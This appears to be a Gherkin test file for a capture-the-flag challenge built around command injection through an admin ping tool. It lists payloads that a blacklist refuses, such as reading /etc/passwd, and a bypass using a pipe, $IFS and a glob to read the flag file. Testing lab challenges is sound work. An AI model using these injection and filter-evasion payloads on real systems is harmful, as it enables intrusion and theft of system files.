Feature: Challenge 3 - Server Check
  As an attacker with an admin session
  I want the ping tool to run my own commands
  So that I can read flag 3 from the server

  Scenario Outline: The blacklist refuses obvious payloads
    Given I am logged in as admin through the login injection
    When I ping "<host>"
    Then the page contains "Forbidden input detected"

    Examples:
      | host            |
      | 127.0.0.1;id    |
      | 127.0.0.1 id    |
      | 1\|cat /etc/passwd |
      | flag            |

  @posix
  Scenario: A pipe, $IFS and a glob get around the blacklist
    Given I am logged in as admin through the login injection
    When I ping "127.0.0.1|head$IFS{flag_dir}/fl*"
    Then the page shows the flag of challenge 3

  Scenario: Customers cannot open the admin tools
    Given I am logged in as "alice" with password "alice2026!"
    When I open "/admin/tools"
    Then the page status is 403
